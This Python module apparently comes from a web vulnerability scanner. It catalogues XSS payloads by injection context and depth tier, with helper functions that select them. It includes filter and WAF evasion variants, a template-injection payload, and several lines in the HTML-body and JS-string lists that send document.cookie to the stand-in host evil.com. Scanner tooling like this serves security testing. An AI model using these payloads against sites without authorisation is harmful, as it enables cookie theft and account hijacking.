from collections.abc import Callable
from dataclasses import dataclass
from functools import partial

TIER_ORDER: dict[str, int] = {"fast": 0, "standard": 1, "deep": 2}


@dataclass
class XssPayload:
    value: str
    context: str
    description: str
    tier: str = "standard"


HTML_BODY_PAYLOADS: list[XssPayload] = [
    XssPayload("<script>alert(1)</script>", "html_body", "Basic script injection", tier="fast"),
    XssPayload("<img src=x onerror=alert(1)>", "html_body", "Image onerror handler", tier="fast"),
    XssPayload("<svg onload=alert(1)>", "html_body", "SVG onload handler"),
    XssPayload("<body onload=alert(1)>", "html_body", "Body onload handler"),
    XssPayload("<details ontoggle=alert(1) open>", "html_body", "WAF evasion via details ontoggle"),
    XssPayload("<scr<script>ipt>alert(1)</scr<script>ipt>", "html_body", "Filter evasion via nested script tags"),
    XssPayload("<video><source onerror=\"javascript:alert(1)\">", "html_body", "HTML5 video source onerror"),
    XssPayload("<img src=x onerror=alert('XSS')//", "html_body", "Self-closing img onerror"),
    XssPayload("<img src=x:alert(alt) onerror=eval(src) alt=xss>", "html_body", "Img eval-based onerror"),
    XssPayload("<script>fetch('http://evil.com/?'+document.cookie)</script>", "html_body", "Cookie exfiltration via fetch"),
    XssPayload("<script>console.log('XSS')</script>", "html_body", "Stealth console.log (stored XSS)"),
    XssPayload("<svg/onload=alert(1)>", "html_body", "SVG onload without space (slash form)"),
    XssPayload("<ScRiPt>alert(1)</ScRiPt>", "html_body", "Mixed-case script tag"),
    XssPayload("<video src=1 onerror=alert(1)>", "html_body", "Video src onerror handler"),
    XssPayload("<input autofocus onfocus=alert(1)>", "html_body", "Input autofocus onfocus handler"),
    XssPayload("<img src=x onerror=alert('XSS');>", "html_body", "Img onerror with quoted alert", tier="deep"),
    XssPayload(
        '<image xlink:href="http://127.0.0.1/x.svg">',
        "html_body",
        "SVG image xlink:href remote SVG",
        tier="deep",
    ),
]

ATTR_BREAKOUT_PAYLOADS: list[XssPayload] = [
    XssPayload('" onmouseover=alert(1) "', "html_attr", "Double-quote attr breakout", tier="fast"),
    XssPayload("' onfocus=alert(1) '", "html_attr", "Single-quote attr breakout", tier="fast"),
    XssPayload('"><script>alert(1)</script>', "html_attr", "Tag close + script injection"),
    XssPayload('" autofocus onfocus=alert(1) "', "html_attr", "Autofocus onfocus handler"),
    XssPayload('" onclick=alert(1)//<button \' onclick=alert(1)//> */ alert(1)//', "html_attr", "Polyglot across contexts"),
    XssPayload('"><svg onload=alert(1)>', "html_attr", "Double-quote breakout into svg onload"),
    XssPayload('" autofocus onfocus="alert(1)', "html_attr", "Attribute injection autofocus onfocus"),
    XssPayload('"><img src=x onerror=alert(1)>', "html_attr", "Double-quote breakout into img onerror"),
    XssPayload('" onmouseover="alert(1)', "html_attr", "Attribute injection onmouseover", tier="deep"),
]

JS_STRING_PAYLOADS: list[XssPayload] = [
    XssPayload("';alert(1)//", "js_string", "Single-quote JS string breakout", tier="fast"),
    XssPayload('";alert(1)//', "js_string", "Double-quote JS string breakout"),
    XssPayload("`;alert(1)//", "js_string", "Template-literal JS string breakout"),
    XssPayload("</script><script>alert(1)</script>", "js_string", "Script tag close + open", tier="fast"),
    XssPayload("';document.location='http://evil.com/?'+document.cookie//", "js_string", "Cookie steal via JS breakout"),
    XssPayload("';fetch('http://evil.com/?c='+document.cookie)//", "js_string", "Cookie steal via fetch breakout"),
    XssPayload("\\';alert(1)//", "js_string", "Escaped single-quote JS string breakout"),
]

URL_CONTEXT_PAYLOADS: list[XssPayload] = [
    XssPayload("javascript:alert(1)", "url", "Javascript pseudo-protocol", tier="fast"),
    XssPayload("javascript:confirm('XSS')", "url", "Javascript confirm dialog"),
    XssPayload("data:text/html,<script>alert(1)</script>", "url", "Data URI script injection"),
    XssPayload("data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==", "url", "Data URI base64-encoded script"),
]

COMMENT_BREAKOUT_PAYLOADS: list[XssPayload] = [
    XssPayload("--><script>alert(1)</script>", "html_comment", "HTML comment close + script injection", tier="fast"),
    XssPayload("--!><img src=x onerror=alert(1)>", "html_comment", "HTML comment close + img onerror"),
    XssPayload("--><svg onload=alert(1)>", "html_comment", "HTML comment close + svg onload"),
]


SVG_NAMESPACE_PAYLOADS: list[XssPayload] = [
    XssPayload("javascript:alert(1)", "svg_namespace", "SVG xlink:href JS protocol", tier="fast"),
    XssPayload("data:text/html,<script>alert(1)</script>", "svg_namespace", "SVG xlink:href data URI"),
]


def _validate_depth(depth: str) -> None:
    if depth not in TIER_ORDER:
        raise ValueError(f"invalid depth '{depth}' - expected fast|standard|deep")


def get_payloads_for_context(context: str, depth: str = "deep") -> list[XssPayload]:
    """Return the payloads for ``context`` whose tier does not exceed ``depth``.

    Tiers are cumulative: ``standard`` is a superset of ``fast`` and ``deep``
    is a superset of ``standard``. A tier added in the future as ``deep`` is
    only returned when ``depth="deep"``. The default ``depth="deep"`` keeps
    the historical full-list behaviour.

    Args:
        context: Reflection context name (unknown contexts return ``[]``).
        depth: One of ``fast``, ``standard`` or ``deep``.

    Raises:
        ValueError: If ``depth`` is not a valid tier.
    """
    _validate_depth(depth)
    mapping = {
        "html_body": HTML_BODY_PAYLOADS,
        "html_attr": ATTR_BREAKOUT_PAYLOADS,
        "js_string": JS_STRING_PAYLOADS,
        "url": URL_CONTEXT_PAYLOADS,
        "html_comment": COMMENT_BREAKOUT_PAYLOADS,
        "svg_namespace": SVG_NAMESPACE_PAYLOADS,
    }
    limit = TIER_ORDER[depth]
    return [p for p in mapping.get(context, []) if TIER_ORDER[p.tier] <= limit]


def get_payloads_for_context_for(depth: str = "deep") -> Callable[[str], list[XssPayload]]:
    """Return a one-argument ``context -> payloads`` callable bound to ``depth``.

    Raises:
        ValueError: If ``depth`` is not a valid tier.
    """
    _validate_depth(depth)
    return partial(get_payloads_for_context, depth=depth)


# Stored XSS payloads — single source for shared/scan/stages/xss_stages.py:StoredStage
STORED_PAYLOADS: list[str] = [
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "{{constructor.constructor('alert(1)')()}}",
]
